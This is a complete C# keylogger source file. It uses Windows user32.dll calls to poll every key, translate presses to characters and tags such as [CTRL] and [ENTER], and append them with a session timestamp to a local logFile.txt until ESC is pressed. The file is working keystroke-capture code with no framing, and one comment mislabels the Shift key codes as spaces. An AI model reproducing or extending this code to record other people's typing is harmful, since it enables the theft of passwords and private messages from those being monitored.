using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;

//  Listening functions 
[DllImport("user32.dll")]
static extern short GetAsyncKeyState(int vKey);

[DllImport("user32.dll")]
static extern int ToUnicode(uint virtualKey, uint scanCode, byte[] keyState, [Out, MarshalAs(UnmanagedType.LPWStr)] StringBuilder receiveBuffer, int bufferSize, uint flags);

[DllImport("user32.dll")]
static extern bool GetKeyboardState(byte[] lpKeyState); // Figure out key combos

[DllImport("user32.dll")]
static extern uint MapVirtualKey(uint uCode, uint uMapType);

string GetKeyDisplay(int vkCode)
{

    switch (vkCode)
    {
        case 8:  return " [BACKSPACE] ";
        case 9:  return " [TAB] ";
        case 13: return " [ENTER]\n";
        case 27: return " [ESC]\n";
        case 20: return " [CAPSLOCK] ";
        case 16: case 160: case 161: return ""; // Don't log spaces
        case 17: case 162: case 163: return " [CTRL] ";
        case 18: case 164: case 165: return " [ALT] ";
    }

    byte[] keyState = new byte[256];
    GetKeyboardState(keyState);
    uint scanCode = MapVirtualKey((uint)vkCode, 0);
    StringBuilder sb = new StringBuilder(5);
    
    int result = ToUnicode((uint)vkCode, scanCode, keyState, sb, sb.Capacity, 0);
    
    if (result > 0) return sb.ToString();

    // uncaptured keys
    return $" [{vkCode}] ";
}

bool[] keyPressed = new bool[256];

using (var logFile = new StreamWriter("logFile.txt", append: true))
{
    logFile.AutoFlush = true;
    logFile.WriteLine($"\n=== Session: {DateTime.Now} ===");

    while (true)
    {
        for (int i = 0; i < 256; i++) // loop over all inputs over and over
        {
            short keyState = GetAsyncKeyState(i);
            bool isPressed = (keyState != 0);

            if (isPressed && !keyPressed[i])
            {
                string display = GetKeyDisplay(i);
                
                if (!string.IsNullOrEmpty(display))
                {
                    logFile.Write(display);
                }

                keyPressed[i] = true;
                if (i == 27) return; // Exit on ESC
            }
            else if (!isPressed)
            {
                keyPressed[i] = false;
            }
        }
    }
}